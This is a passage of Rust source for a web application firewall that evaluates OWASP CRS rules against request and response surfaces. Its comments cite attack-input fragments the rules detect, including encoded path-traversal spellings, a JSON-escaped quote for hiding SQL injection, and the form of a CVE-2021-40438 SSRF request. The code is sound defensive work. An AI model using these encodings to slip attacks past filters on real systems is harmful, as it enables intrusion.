/// (which HTTP itself mandates) would collapse them onto each other and make
/// the accessor read a header the rule did not ask for.
#[derive(Debug, Clone, PartialEq, Eq)]
struct NamedHeaders {
    /// The other surfaces the rule names, or `Surfaces(0)` when it names none.
    surfaces: Surfaces,
    /// Lower-cased header names, sorted and deduplicated by
    /// [`Field::parse`] so that two spellings of one variable list compare
    /// equal and a lookup is bounded by the rule's own name count.
    names: Box<[Box<str>]>,
}

/// Prefix that marks a field-name token as naming one request header.
///
/// `:` cannot occur in an HTTP field name (RFC 9110 §5.6.2 `token`) and no
/// surface name contains one, so the prefix can never be confused with either.
const HEADER_TOKEN: &str = "header:";

/// `true` for a byte an HTTP field name may contain.
///
/// RFC 9110 §5.6.2 `token`, minus `+`: the composite-field grammar uses `+` as
/// its separator, so a header whose name contained one could not be spelled.
/// No such header exists in practice, and rejecting it here means the
/// converter emits a sentinel and the gap is named in the startup WARN,
/// instead of the name being silently split into two.
const fn is_header_name_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric()
        || matches!(
            b,
            b'!' | b'#' | b'$' | b'%' | b'&' | b'\'' | b'*' | b'-' | b'.' | b'^' | b'_' | b'`' | b'|' | b'~'
        )
}

/// Strip an optional `:port` suffix (and IPv6 brackets) from a host string.
fn strip_host_port(raw: &str) -> &str {
    let trimmed = raw.trim();
    if let Some(rest) = trimmed.strip_prefix('[')
        && let Some((addr, _)) = rest.split_once(']')
    {
        return addr;
    }
    trimmed.rsplit_once(':').map_or(trimmed, |(h, _)| h)
}

/// A request location a CRS rule can be evaluated against.
///
/// Every variant is backed by a real accessor, so a rule that compiles is
/// guaranteed to be evaluable.  Unknown names are rejected at load time
/// ([`RejectReason::UnsupportedField`]) rather than silently never matching.
#[derive(Debug, Clone, PartialEq, Eq)]
enum Field {
    /// Several request surfaces at once; `all` is the full set.
    Multi(Surfaces),
    Method,
    /// `REQUEST_URI` / `REQUEST_FILENAME` / `REQUEST_BASENAME` / `PATH_INFO` —
    /// the path as the parser decoded it.
    Path,
    /// `REQUEST_URI_RAW` / `REQUEST_LINE` — the request target exactly as
    /// received: the path, then `?` and the raw query when there is one
    /// ([`RequestView::uri_raw`]).
    ///
    /// Kept apart from [`Self::Path`] because CRS depends on the difference:
    /// CRS-920610 flags a raw `#` in the URI and must not see a legitimately
    /// escaped `%23` as one, while CRS-930100's traversal pattern is a
    /// catalogue of `%2f` / `%c0%af` spellings that only exist before decoding.
    PathRaw,
    Query,
    /// Request body preview (lossy UTF-8).
    Body,
    ContentLength,
    ContentType,
    UserAgent,
    PathLength,
    QueryArgCount,
    /// Every request header — names *and* values.
    ///
    /// This deliberately differs from [`super::SCANNED_HEADERS`], the curated
    /// 7-header list used by the heuristic SQLi/XSS/RCE checks to bound false
    /// positives.  CRS `headers` rules derive from
    /// `REQUEST_HEADERS_NAMES|REQUEST_HEADERS`, whose semantics are "all
    /// headers"; narrowing them to the curated list would silently weaken the
    /// rule (e.g. CRS-921140 header-injection detection).
    Headers,
    /// Each individual cookie **value** (CRS `REQUEST_COOKIES`).
    ///
    /// Split per-cookie rather than matching the whole `Cookie` header,
    /// because CRS cookie rules count characters *within one cookie value*;
    /// running them over the concatenated header would fire on any request
    /// carrying several ordinary cookies.
    Cookies,
    HeaderReferer,
    HeaderHost,
    HeaderRange,
    /// `REQUEST_HEADERS:<name>` for one or more headers named in the rule,
    /// plus any other surfaces the same rule lists.
    ///
    /// Spelled `header:<name>` in a field name, and joined with `+` like every
    /// other surface: CRS-933110 is `files+header:x-file-name+header:x-filename
    /// +header:x.filename+header:x_filename`.
    ///
    /// Reads exactly the headers named and nothing else. A header the request
    /// does not carry yields **no value at all** rather than an empty one,
    /// which is what upstream does (the collection simply has no member) and
    /// is what keeps a negated rule such as CRS-920600 off every request that
    /// omits the header.
    Named(NamedHeaders),
    /// `&REQUEST_HEADERS:<name>` — how many times the header occurs.
    ///
    /// The engine folds repeated headers into a map, so the only values this
    /// can ever produce are `0` and `1`; that is enough for the
    /// presence/absence tests CRS chains on (`&REQUEST_HEADERS:Referer @eq 0`
    /// in CRS-943120) and not enough for anything else, which
    /// [`Loader::compile_condition`] rejects rather than silently never
    /// matching.
    HeaderCount(&'static str),
    /// Off-domain URL reference in `ARGS` compared against request `Host`
    /// (`CRS-931130` chained `TX:/rfi_parameter_.*/` semantics).
    ArgsOffDomainUrl,
    /// A single named cookie (`REQUEST_COOKIES:<name>`), such as `$Version`
    /// for `CRS-921250`. Scalar because it reads one cookie name.
    CookieNamed(Box<str>),
    /// `ModSecurity` `RESPONSE_BODY` — one inspection window of the body the
    /// origin sent back, as lossy UTF-8 and **undecoded**.
    ///
    /// Undecoded is not an omission. `RESPONSE_BODY` upstream is the bytes the
    /// origin produced; the `RESPONSE-95x` rules match literal error text
    /// (`ORA-00933`, `<?php`, `C:\inetpub`) that a percent-decode could only
    /// corrupt, and none of them declares a `t:` chain beyond `t:none` /
    /// `t:lowercase`, which the rule's own chain applies.
    ResponseBody,
    /// `ModSecurity` `RESPONSE_STATUS` — the upstream status code, rendered as
    /// the three-digit string the CRS regexes are written against
    /// (`^5\d{2}$` in `950100`).
    ResponseStatus,
}

/// Headers `count_header_<name>` may name.
///
/// Not the readable inventory: since [`Field::Named`] landed the engine can
/// *read* any header, and this list is the smaller set it can be asked to
/// *count*. It stays a closed list because a count spells its header name with
/// underscores standing for hyphens, which cannot distinguish `X-Filename`
/// from `X_Filename`; a rule that needs that distinction reads the header
/// instead. Widening it is also a policy change, not just a capability one —
/// see `COUNT_MAPPED_HEADERS` in `rules/tools/modsec2yaml.py`, which is the
/// gate that decides which `&REQUEST_HEADERS:<name>` rules are emitted at all.
const COUNTABLE_HEADERS: [&str; 6] = [
    "content-type",
    "content-length",
    "user-agent",
    "referer",
    "host",
    "range",
];

impl Field {
    fn parse(name: &str) -> Option<Self> {
        if let Some(header) = name
            .strip_prefix("count_header_")
            .or_else(|| name.strip_prefix("header_count:"))
        {
            let wanted = header.replace('_', "-").to_ascii_lowercase();
            let known = COUNTABLE_HEADERS.iter().find(|h| **h == wanted)?;
            return Some(Self::HeaderCount(known));
        }
        if let Some(cookie) = name.strip_prefix("cookie:") {
            let trimmed = cookie.trim();
            if !trimmed.is_empty() && trimmed.bytes().all(|b| b.is_ascii_graphic() && b != b';' && b != b'=') {
                return Some(Self::CookieNamed(trimmed.into()));
            }
            return None;
        }
        if name == "args_off_domain_url" {
            return Some(Self::ArgsOffDomainUrl);
        }
        // `header:<name>` tokens name individual request headers and may be
        // mixed with ordinary surfaces in the same `+` list.  Handled before
        // the table below because a header name is data, not a keyword.
        if name.split('+').any(|token| token.starts_with(HEADER_TOKEN)) {
            return Self::parse_named(name);
        }
        Some(match name {
            "all" => Self::Multi(Surfaces::ALL),
            "method" => Self::Method,
            "path" => Self::Path,
            "path_raw" => Self::PathRaw,
            "query" => Self::Query,
            "body" => Self::Body,
            "content_length" => Self::ContentLength,
            "content_type" | "header_content_type" => Self::ContentType,
            "user_agent" | "header_user_agent" => Self::UserAgent,
            "path_length" => Self::PathLength,
            "query_arg_count" => Self::QueryArgCount,
            "headers" => Self::Headers,
            "cookies" => Self::Cookies,
            "header_referer" => Self::HeaderReferer,
            "header_host" => Self::HeaderHost,
            "header_range" => Self::HeaderRange,
            "response_body" => Self::ResponseBody,
            "response_status" => Self::ResponseStatus,
            // Collections evaluated one member at a time. They have no
            // dedicated `Field` variant because the surface bitset already
            // distinguishes GET from POST and names from values, and a rule
            // naming several of them at once must be one field.
            //
            // The `ARGS` family comes from a urlencoded split; `files`,
            // `files_names` and `multipart_part_headers` come from the
            // `multipart/form-data` parser, one value per part (or per part
            // header line).
            "args"
            | "args_get"
            | "args_post"
            | "args_names"
            | "args_get_names"
            | "args_post_names"
            | "cookies_names"
            | "files"
            | "files_names"
            | "multipart_part_headers"
            // `XML:/*` is a single value and `XML://@*` a collection, but both
            // are only populated when the XML body processor ran, so they live
            // in the surface bitset next to the other body-derived surfaces.
            | "xml_text"
            | "xml_attrs"
            // `REQUEST_FILENAME` of the rules CRS-941010 may exempt from it.
            | "path_xss" => Self::Multi(Surfaces::parse(name)?),
            // Composite surface list, e.g. `args+cookies`.  Requires a `+` so a
            // single-surface rule keeps using its dedicated field and there is
            // exactly one spelling per meaning.
            multi if multi.contains('+') => Self::Multi(Surfaces::parse(multi)?),
            _ => return None,
        })
    }

    /// Parse a `+` list that contains at least one `header:<name>` token.
    ///
    /// Returns `None` — so the rule is rejected at load time and named in the
    /// startup WARN — for an empty or non-`token` header name, for a name
    /// repeated within the list, and for any non-header token `Surfaces` does
    /// not know. Nothing here falls back to a wider field: a field name that
    /// cannot be read exactly is not read at all.
    fn parse_named(name: &str) -> Option<Self> {
        let mut names: Vec<Box<str>> = Vec::new();
        let mut surface_bits = 0u32;
        for token in name.split('+') {
            let Some(header) = token.strip_prefix(HEADER_TOKEN) else {
                // An ordinary surface sharing the list, e.g. the `files` in
                // CRS-933110.  Parsed one token at a time so an overlap
                // between two of them is still refused.
                let surfaces = Surfaces::parse(token)?;
                if surface_bits & surfaces.0 != 0 {
                    return None;
                }
                surface_bits |= surfaces.0;
                continue;
            };
            if header.is_empty() || !header.bytes().all(is_header_name_byte) {
                return None;
            }
            names.push(header.to_ascii_lowercase().into_boxed_str());
        }
        // Sorting makes the field order-insensitive the way a surface bitset
        // already is, so `files+header:a` and `header:a+files` are one field;
        // the duplicate check rides on the sort.
        names.sort_unstable();
        let before = names.len();
        names.dedup();
        if names.is_empty() || names.len() != before {
            return None;
        }
        Some(Self::Named(NamedHeaders {
            surfaces: Surfaces(surface_bits),
            names: names.into_boxed_slice(),
        }))
    }

    /// `false` for fields that expand to several values; scalar comparisons
    /// (`equals` / `not_in` / `not_in_policy` / `gt` / `lt`) are not
    /// meaningful on those.
    ///
    /// One named header on its own *is* a single value — that is what makes
    /// CRS-920520 (`REQUEST_HEADERS:Accept-Encoding "@gt 100"` under
    /// `t:length`) expressible — but a list of them, or one mixed with other
    /// surfaces, is not.
    fn is_scalar(&self) -> bool {
        match self {
            Self::Multi(_) | Self::Headers | Self::Cookies | Self::ArgsOffDomainUrl => false,
            Self::Named(named) => named.surfaces.0 == 0 && named.names.len() == 1,
            _ => true,
        }
    }

    /// `true` for the fields that can only be read once the origin has answered.
    ///
    /// This is what decides which pipeline a rule joins: a rule naming one of
    /// these is a `phase:4` rule and is evaluated by [`ResponseCheck`], never by
    /// [`Check`]. Splitting on the field rather than on a declared `phase:` key
    /// keeps the two in agreement by construction — a rule cannot end up in the
    /// request pipeline reading a surface that does not exist there.
    const fn is_response(&self) -> bool {
        matches!(self, Self::ResponseBody | Self::ResponseStatus)
    }

    /// The single value of a scalar field, or `None` for multi-valued fields
    /// and for scalar fields absent from the request.
    fn scalar<'v>(&self, view: &'v RequestView<'_>) -> Option<Cow<'v, str>> {
        let ctx = view.ctx;
        let header = |name: &str| ctx.headers.get(name).map(|v| Cow::Borrowed(v.as_str()));
        match self {
            // A lone named header is the one `Named` shape that is scalar; the
            // rest are answered by `collect_values` / `any_value_masked`.
            Self::Named(named) if self.is_scalar() => named.names.first().and_then(|n| header(n)),
            Self::Method => Some(Cow::Borrowed(ctx.method.as_str())),
            Self::Path => Some(Cow::Borrowed(view.path.as_ref())),
            Self::PathRaw => Some(Cow::Borrowed(view.uri_raw.as_ref())),
            Self::Query => Some(Cow::Borrowed(view.query.as_ref())),
            Self::Body => Some(Cow::Borrowed(view.body.as_ref())),
            Self::ContentLength => Some(Cow::Owned(ctx.content_length.to_string())),
            Self::ContentType => header("content-type"),
            Self::UserAgent => header("user-agent"),
            Self::HeaderReferer => header("referer"),
            // The raw `Host` request header, *not* the matched vhost name —
            // CRS-920350 exists precisely to flag a Host header the site
            // configuration would not have produced.
            Self::HeaderHost => header("host"),
            Self::HeaderRange => header("range"),
            Self::PathLength => Some(Cow::Owned(ctx.path.len().to_string())),
            Self::QueryArgCount => {
                let count = ctx.query.split('&').filter(|s| !s.is_empty()).count();
                Some(Cow::Owned(count.to_string()))
            }
            Self::HeaderCount(name) => Some(Cow::Borrowed(if ctx.headers.contains_key(*name) { "1" } else { "0" })),
            Self::CookieNamed(target) => cookie_pairs(ctx)
                .find(|(name, _)| name.eq_ignore_ascii_case(target))
                .map(|(_, val)| Cow::Borrowed(val)),
            // `None` when the view has no response attached, which is every
            // request-phase evaluation. That is the safety property that makes
            // the split cheap: even if a response rule reached the request
            // pipeline it would read nothing and could not match, rather than
            // matching some unrelated request surface.
            Self::ResponseBody => view.response.as_ref().map(|r| Cow::Borrowed(r.body.as_ref())),
            Self::ResponseStatus => view.response.as_ref().map(|r| Cow::Borrowed(r.status.as_str())),
            Self::Multi(_) | Self::Headers | Self::Cookies | Self::Named(_) | Self::ArgsOffDomainUrl => None,
        }
    }

    /// Every value this field expands to, materialised.
    ///
    /// Only chained rules need this: a single-condition rule is answered by
    /// [`Self::any_value_masked`], which short-circuits and allocates nothing.  A
    /// chain has to know *which* values matched so that a later
    /// `matched_value` (`ModSecurity` `MATCHED_VARS`) condition can be applied
    /// to them, so the whole expansion is collected — but only after the head
    /// condition has already matched, so this never runs on ordinary traffic.
    fn collect_values<'v>(&self, view: &'v RequestView<'_>) -> Vec<Cow<'v, str>> {
        self.collect_values_masked(view, Sides::ALL)
    }

    /// [`Self::collect_values`] restricted to the values from `sides`, in the
    /// same order.
    fn collect_values_masked<'v>(&self, view: &'v RequestView<'_>, sides: Sides) -> Vec<Cow<'v, str>> {
        let ctx = view.ctx;
        match self {
            Self::Multi(s) => Self::collect_surfaces(s.within(sides), view),
            Self::Named(named) => {
                let mut out = Self::collect_surfaces(named.surfaces.within(sides), view);
                if sides.has(Sides::HEAD) {
                    out.extend(
                        named
                            .names
                            .iter()
                            .filter_map(|name| ctx.headers.get(&**name).map(|v| Cow::Borrowed(v.as_str()))),
                    );
                }
                out
            }
            Self::Headers if sides.has(Sides::HEAD) => ctx
                .headers
                .iter()
                .flat_map(|(name, value)| [Cow::Borrowed(name.as_str()), Cow::Borrowed(value.as_str())])
                .collect(),
            Self::Cookies if sides.has(Sides::HEAD) => view.request_cookies().map(Cow::Borrowed).collect(),
            Self::ArgsOffDomainUrl => Self::collect_surfaces(Surfaces(Surfaces::ARGS).within(sides), view),
            Self::Headers | Self::Cookies => Vec::new(),
            _ if sides.has(self.side_mask()) => self.scalar(view).into_iter().collect(),
            _ => Vec::new(),
        }
    }

    /// The parts of the request this field reads.
    ///
    /// No wildcard arm, so a new variant fails to compile until it is given a
    /// side. A response field is never split: it belongs to the response
    /// pipeline, and a rule that read one in the request pipeline would be
    /// evaluated in full (see [`RuleSplit`]).
    const fn side_mask(&self) -> Sides {
        match self {
            Self::Multi(s) => Sides::of(*s),
            Self::ArgsOffDomainUrl => Sides::of(Surfaces(Surfaces::ARGS)),
            Self::Named(named) => Sides::of(named.surfaces).union(Sides::HEAD),
            Self::Body => Sides::BODY,
            Self::Method
            | Self::Path
            | Self::PathRaw
            | Self::Query
            | Self::ContentLength
            | Self::ContentType
            | Self::UserAgent
            | Self::PathLength
            | Self::QueryArgCount
            | Self::Headers
            | Self::Cookies
            | Self::CookieNamed(_)
            | Self::HeaderReferer
            | Self::HeaderHost
            | Self::HeaderRange
            | Self::HeaderCount(_) => Sides::HEAD,
            Self::ResponseBody | Self::ResponseStatus => Sides::RESPONSE,
        }
    }

    /// Materialise every value the surfaces in `s` expand to.
    ///
    /// Split out of [`Self::collect_values`] so [`Self::Named`] can reuse it
    /// verbatim: a rule that names both a surface and a header must read the
    /// surface exactly as a rule that names it alone does.
    fn collect_surfaces<'v>(s: Surfaces, view: &'v RequestView<'_>) -> Vec<Cow<'v, str>> {
        let ctx = view.ctx;
        let mut out: Vec<Cow<'v, str>> = Vec::new();
        let header = |name: &str, out: &mut Vec<Cow<'v, str>>| {
            if let Some(value) = ctx.headers.get(name) {
                out.push(Cow::Borrowed(value.as_str()));
            }
        };
        if s.has(Surfaces::PATH) || (s.has(Surfaces::PATH_XSS) && !view.path_is_plain()) {
            out.push(Cow::Borrowed(view.path.as_ref()));
        }
        if s.has(Surfaces::PATH_RAW) {
            out.push(Cow::Borrowed(view.uri_raw.as_ref()));
        }
        if s.has(Surfaces::QUERY) {
            out.push(Cow::Borrowed(view.query.as_ref()));
        }
        if view.body_surface_applies(s) {
            out.push(Cow::Borrowed(view.body.as_ref()));
        }
        if s.has(Surfaces::XML_TEXT) && !view.xml().text.is_empty() {
            out.push(Cow::Borrowed(view.xml().text.as_str()));
        }
        if s.has(Surfaces::XML_ATTRS) {
            out.extend(view.xml().attrs.iter().map(|v| Cow::Borrowed(v.as_str())));
        }
        if s.has(Surfaces::ARGS_GET) {
            out.extend(view.args_get().values().map(Cow::Borrowed));
        }
        if s.has(Surfaces::ARGS_GET_NAMES) {
            out.extend(view.args_get().names().map(Cow::Borrowed));
        }
        if s.has(Surfaces::ARGS_POST) {
            out.extend(view.args_post().values().map(Cow::Borrowed));
        }
        if s.has(Surfaces::ARGS_POST_NAMES) {
            out.extend(view.args_post().names().map(Cow::Borrowed));
        }
        if s.has(Surfaces::FILES) {
            out.extend(view.multipart_files().iter().map(|v| Cow::Borrowed(v.as_str())));
        }
        if s.has(Surfaces::FILES_NAMES) {
            out.extend(view.multipart_files_names().iter().map(|v| Cow::Borrowed(v.as_str())));
        }
        if s.has(Surfaces::MULTIPART_PART_HEADERS) {
            out.extend(view.multipart_part_headers().iter().map(|v| Cow::Borrowed(v.as_str())));
        }
        if s.has(Surfaces::COOKIES) {
            out.extend(view.request_cookies().map(Cow::Borrowed));
        }
        if s.has(Surfaces::COOKIE_NAMES) {
            out.extend(cookie_names(ctx).map(Cow::Borrowed));
        }
        if s.has(Surfaces::HEADER_VALUES) {
            out.extend(ctx.headers.values().map(|v| Cow::Borrowed(v.as_str())));
        }
        if s.has(Surfaces::USER_AGENT) {
            header("user-agent", &mut out);
        }
        if s.has(Surfaces::REFERER) {
            header("referer", &mut out);
        }
        out
    }

    /// Apply `f` to every value this field expands to from `sides`,
    /// short-circuiting on the first `true`. [`Sides::ALL`] is every value.
    ///
    /// Values arrive as the request parser produced them; the caller applies
    /// the rule's own `t:` chain on top. Masking only leaves values out: the
    /// values from one side are tried in the same order whatever the mask.
    fn any_value_masked(&self, view: &RequestView<'_>, sides: Sides, mut f: impl FnMut(&str) -> bool) -> bool {
        let ctx = view.ctx;
        match self {
            Self::Multi(s) => Self::any_surface(s.within(sides), view, &mut f),
            // Named headers are tried after the surfaces so a rule that lists
            // both keeps reading them in the order upstream writes them, and
            // the header map is only probed when no surface answered.
            Self::Named(named) => {
                Self::any_surface(named.surfaces.within(sides), view, &mut f)
                    || (sides.has(Sides::HEAD)
                        && named
                            .names
                            .iter()
                            .any(|name| ctx.headers.get(&**name).is_some_and(|v| test_head_value(&mut f, v))))
            }
            Self::Headers => {
                sides.has(Sides::HEAD)
                    && ctx
                        .headers
                        .iter()
                        .any(|(name, value)| test_head_value(&mut f, name) || test_head_value(&mut f, value))
            }
            Self::Cookies => sides.has(Sides::HEAD) && view.request_cookies().any(|v| test_head_value(&mut f, v)),
            Self::ArgsOffDomainUrl => Self::any_surface(Surfaces(Surfaces::ARGS).within(sides), view, &mut f),
            _ if !sides.has(self.side_mask()) => false,
            _ => {
                let head = self.side_mask() == Sides::HEAD;
                let mut test = |value: &str| if head { test_head_value(&mut f, value) } else { f(value) };
                match self.scalar(view) {
                    Some(Cow::Borrowed(value)) => test(value),
                    // Computed for this call and freed after it
                    // (`Content-Length` and the counts are rendered on
                    // demand): its address is not the value's for the rest of
                    // the request.
                    Some(Cow::Owned(value)) => view.unmemoised(|| test(&value)),
                    None => false,
                }
            }
        }
    }

    /// [`Self::any_value_masked`] restricted to the surface bitset — the shared half
    /// of [`Self::Multi`] and [`Self::Named`].
    fn any_surface(s: Surfaces, view: &RequestView<'_>, f: &mut impl FnMut(&str) -> bool) -> bool {
        let ctx = view.ctx;
        let header =
            |name: &str, f: &mut dyn FnMut(&str) -> bool| ctx.headers.get(name).is_some_and(|v| test_head_value(f, v));
        ((s.has(Surfaces::PATH) || (s.has(Surfaces::PATH_XSS) && !view.path_is_plain()))
            && test_head_value(f, &view.path))
            || (s.has(Surfaces::PATH_RAW) && test_head_value(f, &view.uri_raw))
            || (s.has(Surfaces::QUERY) && test_head_value(f, &view.query))
            || (view.body_surface_applies(s) && f(&view.body))
            || (s.has(Surfaces::XML_TEXT) && !view.xml().text.is_empty() && f(&view.xml().text))
            || (s.has(Surfaces::XML_ATTRS) && view.xml().attrs.iter().any(|v| f(v)))
            || (s.has(Surfaces::ARGS_GET) && view.args_get().values().any(|v| test_head_value(f, v)))
            || (s.has(Surfaces::ARGS_GET_NAMES) && view.args_get().names().any(|v| test_head_value(f, v)))
            || (s.has(Surfaces::ARGS_POST) && view.args_post().values().any(&mut *f))
            || (s.has(Surfaces::ARGS_POST_NAMES) && view.args_post().names().any(&mut *f))
            || (s.has(Surfaces::FILES) && view.multipart_files().iter().any(|v| f(v)))
            || (s.has(Surfaces::FILES_NAMES) && view.multipart_files_names().iter().any(|v| f(v)))
            || (s.has(Surfaces::MULTIPART_PART_HEADERS) && view.multipart_part_headers().iter().any(|v| f(v)))
            || (s.has(Surfaces::COOKIES) && view.request_cookies().any(|v| test_head_value(f, v)))
            || (s.has(Surfaces::COOKIE_NAMES) && cookie_names(ctx).any(|v| test_head_value(f, v)))
            || (s.has(Surfaces::HEADER_VALUES) && ctx.headers.values().any(|v| test_head_value(f, v)))
            || (s.has(Surfaces::USER_AGENT) && header("user-agent", &mut *f))
            || (s.has(Surfaces::REFERER) && header("referer", &mut *f))
    }
}

/// `REQUEST_URI_RAW` of `ctx`: the raw path, then `?` and the raw query when
/// it is not empty.
///
/// The query ends at a `#`: the gateway's HTTP parser cuts the fragment off
/// before a request reaches the engine, and a caller that builds a context
/// with one gets the same request target the parser would have produced.
fn uri_raw(ctx: &RequestCtx) -> Cow<'_, str> {
    let query = ctx.query.split_once('#').map_or(ctx.query.as_str(), |(query, _)| query);
    if query.is_empty() {
        Cow::Borrowed(ctx.path.as_str())
    } else {
        Cow::Owned(format!("{}?{query}", ctx.path))
    }
}

/// `(name, value)` of each cookie in the folded `Cookie` header.
///
/// Neither half is percent-decoded: `ModSecurity` does not decode headers, and
/// the CRS rules that need it attach `t:urlDecodeUni` themselves.
fn cookie_pairs(ctx: &RequestCtx) -> impl Iterator<Item = (&str, &str)> + '_ {
    ctx.headers
        .get("cookie")
        .into_iter()
        .flat_map(|raw| raw.split(';'))
        .map(|pair| {
            let pair = pair.trim();
            pair.split_once('=')
                .map_or((pair, ""), |(name, value)| (name.trim(), value))
        })
}

/// Individual cookie values from the folded `Cookie` header.
fn cookie_values(ctx: &RequestCtx) -> impl Iterator<Item = &str> + '_ {
    cookie_pairs(ctx)
        .map(|(_, value)| value)
        .filter(|value| !value.is_empty())
}

/// Individual cookie names from the folded `Cookie` header
/// (`REQUEST_COOKIES_NAMES`).
fn cookie_names(ctx: &RequestCtx) -> impl Iterator<Item = &str> + '_ {
    cookie_pairs(ctx).map(|(name, _)| name).filter(|name| !name.is_empty())
}

// ── Request view ──────────────────────────────────────────────────────────────

/// One member of the `ARGS` collection, decoded.
///
/// Owned because decoding allocates: the split borrows from the request, but
/// `a%3Db` has to become `a=b` somewhere.  A member whose text needs no
/// decoding still copies — the alternative is a self-referential view, and the
/// copy is bounded by the surface the gateway already capped.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Arg {
    name: String,
    value: String,
}

/// Split a urlencoded surface into `ARGS` members and decode each half.
///
/// The order matters and is `ModSecurity`'s: **split first, decode second**.
/// Decoding the whole surface up front — which is what this engine used to do —
/// turns an encoded `%26` inside a value into a member separator and an encoded
/// `%3D` into a `name=value` split point, so the parameters a rule sees are not
/// the parameters the origin will parse.
fn decode_args(surface: &str) -> Vec<Arg> {
    split_form_args(surface)
        .into_iter()
        .map(|raw| Arg {
            name: percent_decode(raw.name, Plus::IsSpace).into_owned(),
            value: percent_decode(raw.value, Plus::IsSpace).into_owned(),
        })
        .collect()
}

/// One `ARGS_GET` or `ARGS_POST` collection: the members the query split or
/// the body processor produced, then one JSON-unescaped copy of each member
/// whose value holds a backslash escape (B60).
///
/// An origin that JSON-decodes a query parameter (GraphQL over GET), a form
/// field or a multipart part reads `\u0027` as `'`, and the SQL injection
/// chains carry no `t:jsDecode`; the copy is that origin's view of the value,
/// so a payload behind JSON escapes meets the rules a plaintext payload meets.
/// A JSON body member is copied too: the body processor decoded it once, and
/// a member that holds escaped JSON is still escaped after that.
///
/// * **Values only** (lead decision L7): a copy keeps its member's name, and
///   [`Self::names`] reads the originals alone, so `ARGS_NAMES` is unchanged.
/// * **Order**: every copy after every original, in the originals' order, so
///   a rule that matched an original before still matches it first.
/// * **Bound**: copies are made of the members the caps kept, after the fold
///   (`MAX_FORM_ARGS` for a query or a form, the per-window caps for JSON and
///   multipart members), one per member at most, each no longer than its
///   original, since unescaping never lengthens text. A collection therefore
///   holds at most twice the members and twice the bytes it held before.
/// * **Memo**: the copies live in the same owned vector as the originals and
///   keep their addresses for the view's life, which is what keys the
///   transform memo ([`RequestView::transformed`]).
#[derive(Debug)]
struct ArgList {
    /// The originals, then the copies.
    members: Vec<Arg>,
    /// How many of `members` are originals.
    originals: usize,
}

impl ArgList {
    /// `originals` and, after them, their JSON-unescaped copies.
    fn new(originals: Vec<Arg>) -> Self {
        let count = originals.len();
        let mut members = originals;
        let copies: Vec<Arg> = members
            .iter()
            .filter_map(|arg| {
                body_processors::json_unescape_once(&arg.value).map(|value| Arg {
                    name: arg.name.clone(),
                    value,
                })
            })
            .collect();
        members.extend(copies);
        Self {
            members,
            originals: count,
        }
    }

    /// Every value, the originals' first: the `ARGS_GET` / `ARGS_POST`
    /// collection.
    fn values(&self) -> impl Iterator<Item = &str> {
        self.members.iter().map(|arg| arg.value.as_str())
    }

    /// The originals' names: the `ARGS_GET_NAMES` / `ARGS_POST_NAMES`
    /// collection. A copy repeats a name and is not a parameter of its own.
    fn names(&self) -> impl Iterator<Item = &str> {
        self.members.iter().take(self.originals).map(|arg| arg.name.as_str())
    }
}

/// The JSON-unescaped copy of one `REQUEST_COOKIES` value (B60), or `None`
/// when it holds no backslash escape.
///
/// A cookie value is raw in the view (see [`cookie_pairs`]), and a JSON
/// cookie is commonly percent-encoded (`%5Cu0027`), so the copy is the value
/// percent-decoded once, then JSON-unescaped once: what an origin that
/// URL-decodes its cookies and JSON-decodes this one reads. One byte search
/// answers a value with neither `\` nor `%`.
fn cookie_json_unescaped(value: &str) -> Option<String> {
    if !contains_marker(value.as_bytes(), b'\\', b'%') {
        return None;
    }
    body_processors::json_unescape_once(&percent_decode(value, Plus::IsSpace))
}

/// `(chain id, value address, value length)` → that chain's output for that
/// value, or `None` when the chain left it alone.
type TransformMemo = HashMap<(u32, usize, usize), Option<Rc<str>>>;

/// Same key → every form that chain gave that value on the way
/// ([`TransformChain::stages`]), or `None` when no step changed it.
type StagesMemo = HashMap<(u32, usize, usize), Option<Rc<[String]>>>;

/// The response surfaces, attached to a [`RequestView`] for the response phase.
///
/// Kept as an `Option` on the view rather than as a second view type because a
/// CRS response rule is routinely written against request variables too:
/// upstream `954130` chains `RESPONSE_STATUS "!@rx ^404$"` onto a
/// `RESPONSE_BODY` match, and CRS's own justification for `RESPONSE_STATUS`
/// rules is that a response only means something next to the request that
/// provoked it. The response pipeline therefore needs *both* halves under one
/// lifetime, which is also why [`ResponseCtx`] owns its [`RequestCtx`]. `None`
/// on every request-phase evaluation costs one pointer in a struct that is built
/// once per request.
struct ResponseSurfaces<'a> {
    /// `RESPONSE_STATUS`, rendered once as the string the regexes match.
    status: String,
    /// `RESPONSE_BODY`: one inspection window, lossy UTF-8, undecoded. Borrows
    /// the window when it is already valid UTF-8, which is the common case for
    /// the text media types the gateway admits.
    body: Cow<'a, str>,
}

/// The request as `ModSecurity`'s parser hands it to a rule, built once per
/// request.
///
/// `ModSecurity` does not give CRS the bytes off the wire.  Before any rule
/// runs, its parser percent-decodes the URI into `REQUEST_URI` /
/// `REQUEST_FILENAME` and the query/body into the `ARGS` collection; the `t:`
/// chain a rule declares then runs on *that*.  Reproducing the two steps in the
/// right order is what makes a CRS pattern mean the same thing here as
/// upstream, and doing the first step once per request instead of once per rule
/// is what keeps encoded traffic at the cost of unencoded traffic — 200+ rules
/// share these three strings.
///
/// What is deliberately **not** decoded:
///
/// * `REQUEST_URI_RAW` / `REQUEST_LINE` ([`Field::PathRaw`]) — the surface
///   CRS-920610 and CRS-930100 are written against.
/// * `REQUEST_HEADERS`, including `Cookie` — neither `ModSecurity` v2 nor v3
///   percent-decodes a header or a cookie value; the CRS rules that need it
///   attach `t:urlDecodeUni` themselves (CRS-941100, CRS-941181), and decoding
///   headers unasked is what turns an ordinary `Referer` carrying `%5B0%5D`
///   into CRS-932131's shell construct `/name[index]`.
struct RequestView<'a> {
    ctx: &'a RequestCtx,
    /// The response half, present only in the response phase.
    response: Option<ResponseSurfaces<'a>>,
    /// `REQUEST_URI` / `REQUEST_FILENAME`: percent-decoded.  `+` is left alone
    /// — it is a literal plus in a path, not a space.
    path: Cow<'a, str>,
    /// `QUERY_STRING`: the whole query string, percent- and `+`-decoded in
    /// place.  Per-parameter `ARGS` members come from [`Self::args_get`]
    /// instead.
    query: Cow<'a, str>,
    /// `REQUEST_URI_RAW`: the raw path, then `?` and the raw query when the
    /// request has one ([`uri_raw`]). Upstream's variable is the whole
    /// request target; the path alone left CRS-921240's `/?unix:…|http://…`
    /// (CVE-2021-40438), which lives in the query, unread (B04).
    uri_raw: Cow<'a, str>,
    /// `REQUEST_BODY`: the body preview as lossy UTF-8, then percent- and
